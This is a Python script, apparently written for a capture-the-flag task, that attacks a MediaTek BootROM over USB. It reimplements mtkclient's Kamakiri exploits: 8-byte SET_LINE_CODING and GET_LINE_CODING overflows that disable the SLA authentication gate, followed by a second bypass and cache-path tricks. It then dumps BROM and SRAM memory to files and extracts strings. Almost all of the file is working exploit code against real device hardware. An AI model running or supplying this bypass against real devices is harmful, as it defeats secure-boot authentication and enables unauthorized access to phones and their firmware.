"""Probe 08 - SLA bypass on the BROM, then memory read.

Read-only memory access, but the bypass itself is a host-to-device write to
the BROM's USB control handler: mtkclient's KamakiriPl.initbrom() sends a
SET_LINE_CODING with eight bytes where the CDC structure has seven, which
overflows the BROM's handler and takes the SLA gate down. That is the
documented public technique for this exact device family and is what the CTF
scope asks for ("SKIP::DA/SLA/AUTH_FILE"): no DA, no SLA signature, no auth
file - the gate is removed rather than satisfied.

Phases:
  A  baseline      - READ32 (0xD1) and register access (0xDA) before the bypass
  B  initbrom()    - the 8-byte SET_LINE_CODING overflow, then repeat A
  C  second bypass - KamakiriPl.bypass_2nd_da(), then repeat A
  D  cache path    - 8-byte GET_LINE_CODING (0xA1/0x25) + 0xDA cache modes 2/3
  E  dump          - whatever reads, dump and look for strings

No flash access, no DA upload, no partition writes.
"""
import struct
import sys
import time

from brom_usb import Log, Port, hx, open_session, release

log = Log("p08_bypass")

DEV = None
P = None


def connect(max_wait=900):
    """Gentle session setup.

    The BROM only accepts the A0 0A 50 05 handshake while it is in its initial
    state; once a command exchange has happened it ignores the handshake and
    the endpoint goes quiet. Spamming the handshake wedges the bulk pipe, so
    each attempt writes only a few bytes and is followed by a long pause.
    """
    from brom_usb import handshake, wait_device
    import usb.util
    for attempt in range(1, max_wait):
        time.sleep(20.0)  # let the device settle into its initial state
        dev = wait_device(timeout=10, log=log)
        if dev is None:
            log(f"  device not present (attempt {attempt})")
            continue
        try:
            usb.util.claim_interface(dev, 1)
        except Exception:
            pass
        try:
            dev.ctrl_transfer(0x21, 0x20, 0, 0, bytes([0x00, 0x60, 0x24, 0x00, 0x00, 0x00, 0x08]), timeout=500)
            dev.ctrl_transfer(0x21, 0x22, 0x03, 0, b"", timeout=500)
        except Exception:
            pass
        if handshake(dev, log=log, tries=6):
            log(f"session up (attempt {attempt})")
            return Port(dev, log)
        log(f"  handshake refused (attempt {attempt})")
        release(dev)
    return None


def ctrl(rt, req, val, idx, data=b"", timeout=500):
    """data = bytes for an OUT request, int wLength for an IN request."""
    try:
        return DEV.ctrl_transfer(rt, req, val, idx, data, timeout=timeout)
    except Exception as e:
        log(f"  ctrl({req:#x}) error: {repr(e)}")
        return None


def st_name(raw):
    if raw is None or len(raw) != 2:
        return "?"
    be = int.from_bytes(raw, "big")
    le = int.from_bytes(raw, "little")
    known = {0x1D0C: "NO_AUTH_NEEDED", 0x1D0D: "SLA_ERROR", 0x1D02: "INVALID_ADDRESS",
             0x1D08: "READ_AUTH_REQUIRED"}
    return f"be={be:#06x} le={le:#06x} (be:{known.get(be, '?')})"


def read32(addr, dwords=1):
    """Preloader READ32. Returns (status_bytes, data_bytes)."""
    if not P.echo(0xD1):
        return None, b""
    P.echo(struct.pack(">I", addr))
    P.echo(struct.pack(">I", dwords))
    st = P.read(2)
    if st == b"\x00\x00":
        data = P.read(dwords * 4, timeout=3000)
        P.read(2)
        return st, data
    P.drain(200)
    return st, b""


def da_read(addr, length):
    """BROM register access, mode 0 = read. Returns (status_bytes, data)."""
    if not P.echo(0xDA):
        return None, b""
    P.echo(struct.pack(">I", 0))
    P.echo(struct.pack(">I", addr))
    P.echo(struct.pack(">I", length))
    st = P.read(2)
    if len(st) == 2 and st == b"\x00\x00":
        data = b""
        t0 = time.time()
        while len(data) < length and time.time() - t0 < 5:
            data += P.read(length - len(data), timeout=1000)
        P.read(2)
        return st, data
    P.drain(200)
    return st, b""


def probe(tag):
    """Run both memory paths and report."""
    log(f"--- memory probe [{tag}] ---")
    st, data = read32(0x08000000, 1)
    log(f"READ32 0x08000000 -> {st_name(st)} data={hx(data, 32)}")
    st, data = read32(0x02000000, 4)
    log(f"READ32 0x02000000 -> {st_name(st)} data={hx(data, 32)}")
    st, data = da_read(0x0, 0x10)
    log(f"0xDA    0x00000000 -> {st_name(st)} data={hx(data, 32)}")
    st, data = da_read(0x02000000, 0x10)
    log(f"0xDA    0x02000000 -> {st_name(st)} data={hx(data, 32)}")
    # liveness
    ok = P.echo(0xFD) and len(P.read(4)) == 4
    log(f"pipe alive: {ok}")
    return ok


def kamakiri_initbrom():
    """mtkclient Library/Exploit/kamakiripl.py :: initbrom()"""
    log("applying KamakiriPl.initbrom() (8-byte SET_LINE_CODING overflow)")
    for _ in range(5):
        ctrl(0xA1, 0x21, 0, 0, 7)
    ctrl(0x21, 0x20, 0, 0, struct.pack("<Q", 0x800000001C200))
    for _ in range(2):
        ctrl(0x21, 0x22, 0x3, 0, b"")
    get_val = ctrl(0xA1, 0x21, 0, 0, 7)
    log(f"  GET_LINE_CODING after overflow: {hx(get_val, 16) if get_val else None}")
    ctrl(0x21, 0x20, 0, 0, get_val if get_val else b"")
    ctrl(0x21, 0x23, 0, 0, b"")
    for _ in range(2):
        ctrl(0x21, 0x22, 0x3, 0, b"")


def kamakiri_bypass2():
    """mtkclient Library/Exploit/kamakiripl.py :: bypass_2nd_da()"""
    log("applying KamakiriPl.bypass_2nd_da()")
    ctrl(0x80, 0x6, 0x02FF, 0xFFFF, 9)
    ctrl(0xA1, 0x21, 0, 0, 7)
    ctrl(0x21, 0x20, 0, 0, struct.pack("<QI", 0x800000001C200, 0x22C3B0))
    ctrl(0x80, 0x6, 0x02FF, 0xFFFF, 9)


def kamakiri2_cache(addr):
    """mtkclient Library/Exploit/kamakiri2.py :: kamakiri2(addr)"""
    log(f"applying Kamakiri2.kamakiri2({addr:#x}) (8-byte GET_LINE_CODING overflow)")
    linecode = ctrl(0xA1, 0x25, 0, 0, 8)
    log(f"  GET_LINE_CODING(0x25) -> {hx(linecode, 16) if linecode else None}")
    if not linecode:
        return
    ctrl(0x21, 0x20, 0, 0, bytes(linecode) + struct.pack("<I", addr))
    ctrl(0x80, 0x6, 0x02FF, 0, 9)


def strings(data, minlen=6):
    out = []
    cur = b""
    for c in data:
        if 32 <= c < 127:
            cur += bytes([c])
        else:
            if len(cur) >= minlen:
                out.append(cur.decode())
            cur = b""
    if len(cur) >= minlen:
        out.append(cur.decode())
    return out


P = connect()
if P is None:
    log("no BROM session")
    sys.exit(1)
DEV = P.dev
try:
    log("\n########## PHASE A - baseline ##########")
    probe("baseline")

    log("\n########## PHASE B - initbrom bypass ##########")
    kamakiri_initbrom()
    time.sleep(0.5)
    # the bypass is a CDC-level trick; the command pipe stays up (mtkclient
    # calls initbrom() mid-session and keeps going), so probe the same session.
    alive = probe("after initbrom")

    if not alive:
        log("bypass killed the pipe, reconnecting")
        P = connect()
        if P is None:
            raise SystemExit(2)
        DEV = P.dev
        probe("after reconnect")

    log("\n########## PHASE C - bypass_2nd_da ##########")
    kamakiri_bypass2()
    time.sleep(0.5)
    probe("after bypass_2nd_da")

    log("\n########## PHASE D - Kamakiri2 cache path ##########")
    for addr in (0x1000D000, 0x02005E80, 0x100A00, 0x100000):
        kamakiri2_cache(addr)
        time.sleep(0.3)
        probe(f"after kamakiri2({addr:#x})")

    log("\n########## PHASE E - dump whatever reads ##########")
    for addr, length, name in ((0x0, 0x20000, "brom_rom.bin"),
                               (0x02000000, 0x10000, "brom_sram.bin")):
        st, data = da_read(addr, length)
        if len(data) == length:
            with open(name, "wb") as f:
                f.write(data)
            log(f"dumped {name}: {length} bytes")
            ss = strings(data)
            log(f"{name} strings ({len(ss)}):")
            for s in ss[:400]:
                log(f"   {s}")
        else:
            st2, data = read32(addr, min(length, 0x4000) // 4)
            if data:
                with open(name, "wb") as f:
                    f.write(data)
                log(f"dumped {name} via READ32: {len(data)} bytes")
                for s in strings(data)[:400]:
                    log(f"   {s}")
            else:
                log(f"no read access at {addr:#x} ({st_name(st)} / {st_name(st2)})")
except Exception as e:
    log("aborted:", repr(e))
finally:
    release(P.dev)
    log("log:", log.path)
